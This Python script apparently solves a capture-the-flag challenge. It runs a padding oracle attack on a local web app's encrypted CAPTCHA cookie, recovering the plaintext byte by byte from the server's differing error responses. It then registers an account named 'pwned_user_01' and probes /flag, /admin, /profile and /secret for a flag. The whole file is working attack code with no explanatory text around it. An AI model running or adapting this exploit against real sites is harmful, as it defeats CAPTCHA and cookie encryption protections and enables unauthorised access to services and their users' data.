#!/usr/bin/env python3
"""Padding Oracle attack on captcha cookie to decrypt the captcha value, then register."""
import base64
import urllib.request
import urllib.parse
import re
import time

TARGET = "http://127.0.0.1:32782/"
BLOCK_SIZE = 16

def get_fresh_cookies():
    """GET the page to get fresh captcha cookie, session, and csrf_token."""
    req = urllib.request.Request(TARGET, method='GET')
    req.add_header('User-Agent', 'Mozilla/5.0')
    resp = urllib.request.urlopen(req, timeout=10)
    body = resp.read().decode()
    
    # Extract cookies from Set-Cookie headers
    captcha_cookie = None
    session_cookie = None
    for h in resp.headers.get_all('Set-Cookie'):
        if h.startswith('captcha='):
            captcha_cookie = h.split(';')[0].split('=', 1)[1]
        elif h.startswith('session='):
            session_cookie = h.split(';')[0].split('=', 1)[1]
    
    # Extract csrf_token from form
    match = re.search(r'name="csrf_token"[^>]*value="([^"]*)"', body)
    csrf_token = match.group(1) if match else ""
    
    return captcha_cookie, session_cookie, csrf_token

def oracle_probe(captcha_raw_iv, ct, session_cookie, csrf_token):
    """Send a request with modified IV and check padding validity.
    Returns True if padding is VALID (we get 'Invalid CAPTCHA!' 403),
    Returns False if padding is INVALID (we get 'Invalid padding' 200).
    """
    cookie_bytes = bytes(captcha_raw_iv) + ct
    cookie_b64 = base64.b64encode(cookie_bytes).decode()
    
    data = urllib.parse.urlencode({
        'csrf_token': csrf_token,
        'username': 'test_oracle',
        'captcha': 'wrongvalue'
    }).encode()
    
    req = urllib.request.Request(TARGET, data=data, method='POST')
    req.add_header('Cookie', f'captcha={cookie_b64}; session={session_cookie}')
    req.add_header('Content-Type', 'application/x-www-form-urlencoded')
    
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        body = resp.read().decode()
        if "Invalid padding" in body:
            return False
        return True
    except urllib.error.HTTPError as e:
        body = e.read().decode()
        if e.code == 403 and "Invalid CAPTCHA" in body:
            return True
        if "Invalid padding" in body:
            return False
        return False
    except Exception:
        return False

def padding_oracle_decrypt(captcha_b64, session_cookie, csrf_token):
    """Perform byte-by-byte Padding Oracle decryption on the captcha cookie."""
    captcha_raw = bytearray(base64.b64decode(captcha_b64))
    iv = bytearray(captcha_raw[:16])
    ct = bytes(captcha_raw[16:])
    
    print(f"[*] IV: {iv.hex()}")
    print(f"[*] CT: {ct.hex()}")
    
    # Verify baseline
    baseline_valid = oracle_probe(iv, ct, session_cookie, csrf_token)
    print(f"[*] Baseline padding valid: {baseline_valid}")
    
    intermediate = [0] * BLOCK_SIZE
    
    for byte_pos in range(BLOCK_SIZE - 1, -1, -1):
        padding_value = BLOCK_SIZE - byte_pos
        found = False
        
        for guess in range(256):
            test_iv = bytearray(iv)
            
            # Set already-known bytes to produce correct padding
            for k in range(byte_pos + 1, BLOCK_SIZE):
                test_iv[k] = intermediate[k] ^ padding_value
            
            test_iv[byte_pos] = guess
            
            result = oracle_probe(test_iv, ct, session_cookie, csrf_token)
            if result:
                intermediate[byte_pos] = guess ^ padding_value
                found = True
                print(f"  [byte {byte_pos:2d}] intermediate = {intermediate[byte_pos]:#04x} (guess={guess})")
                break
        
        if not found:
            print(f"  [byte {byte_pos:2d}] FAILED!")
            return None
    
    # Compute plaintext: P[i] = D(ct)[i] XOR iv[i]
    plaintext = bytearray(BLOCK_SIZE)
    for i in range(BLOCK_SIZE):
        plaintext[i] = intermediate[i] ^ iv[i]
    
    print(f"\n[*] Raw plaintext hex: {plaintext.hex()}")
    print(f"[*] Raw plaintext repr: {repr(bytes(plaintext))}")
    
    # Remove PKCS7 padding
    pad_len = plaintext[-1]
    if 1 <= pad_len <= 16 and all(b == pad_len for b in plaintext[-pad_len:]):
        captcha_value = bytes(plaintext[:-pad_len]).decode('utf-8', errors='replace')
        print(f"[*] Padding: {pad_len} bytes")
        print(f"[*] DECRYPTED CAPTCHA: '{captcha_value}'")
        return captcha_value
    else:
        print(f"[!] Invalid padding, raw bytes: {plaintext}")
        return None

def register_user(captcha_b64, session_cookie, csrf_token, captcha_value, username):
    """Attempt registration with the decrypted captcha value."""
    data = urllib.parse.urlencode({
        'csrf_token': csrf_token,
        'username': username,
        'captcha': captcha_value
    }).encode()
    
    req = urllib.request.Request(TARGET, data=data, method='POST')
    req.add_header('Cookie', f'captcha={captcha_b64}; session={session_cookie}')
    req.add_header('Content-Type', 'application/x-www-form-urlencoded')
    
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        body = resp.read().decode()
        print(f"\n[*] Registration status: {resp.status}")
        print(f"[*] Registration URL: {resp.url}")
        print(f"[*] Response body (first 1000): {body[:1000]}")
        # Check for new cookies
        for h in resp.headers.get_all('Set-Cookie') or []:
            print(f"[*] Set-Cookie: {h[:100]}")
        return resp, body
    except urllib.error.HTTPError as e:
        body = e.read().decode()
        print(f"\n[!] Registration failed: {e.code}")
        print(f"[!] Body: {body[:500]}")
        return None, body

def main():
    print("=" * 60)
    print("PADDING ORACLE ATTACK - CAPTCHA DECRYPTION")
    print("=" * 60)
    
    # Step 1: Get fresh cookies
    print("\n[*] Step 1: Getting fresh cookies...")
    captcha_b64, session_cookie, csrf_token = get_fresh_cookies()
    print(f"[*] Captcha cookie: {captcha_b64}")
    print(f"[*] Session cookie: {session_cookie[:50]}...")
    print(f"[*] CSRF token: {csrf_token[:50]}...")
    
    # Step 2: Perform Padding Oracle decryption
    print("\n[*] Step 2: Performing Padding Oracle decryption...")
    captcha_value = padding_oracle_decrypt(captcha_b64, session_cookie, csrf_token)
    
    if captcha_value is None:
        print("[!] Decryption failed, retrying with fresh cookies...")
        captcha_b64, session_cookie, csrf_token = get_fresh_cookies()
        captcha_value = padding_oracle_decrypt(captcha_b64, session_cookie, csrf_token)
    
    if captcha_value is None:
        print("[!] Decryption failed twice, aborting.")
        return
    
    print(f"\n[*] === CAPTCHA VALUE: '{captcha_value}' ===")
    
    # Step 3: Register with decrypted captcha
    print("\n[*] Step 3: Registering with decrypted captcha...")
    resp, body = register_user(captcha_b64, session_cookie, csrf_token, captcha_value, "pwned_user_01")
    
    # Step 4: If registration succeeded, look for flag or further attack surface
    if resp and resp.status == 200:
        # Check if flag is in the response
        flag_match = re.search(r'flag\{[^}]+\}', body, re.IGNORECASE)
        if flag_match:
            print(f"\n[!!!] FLAG FOUND: {flag_match.group()}")
        else:
            print("\n[*] No flag in registration response. Exploring further...")
            # Try to access other endpoints
            for path in ['/flag', '/admin', '/profile', '/secret']:
                try:
                    req2 = urllib.request.Request(f"{TARGET.rstrip('/')}{path}", method='GET')
                    if session_cookie:
                        req2.add_header('Cookie', f'session={session_cookie}')
                    resp2 = urllib.request.urlopen(req2, timeout=5)
                    body2 = resp2.read().decode()
                    print(f"[*] GET {path} -> {resp2.status}: {body2[:200]}")
                    flag_match2 = re.search(r'flag\{[^}]+\}', body2, re.IGNORECASE)
                    if flag_match2:
                        print(f"\n[!!!] FLAG FOUND at {path}: {flag_match2.group()}")
                except urllib.error.HTTPError as e:
                    print(f"[*] GET {path} -> {e.code}")
                except Exception as e:
                    print(f"[*] GET {path} -> Error: {e}")

if __name__ == '__main__':
    main()
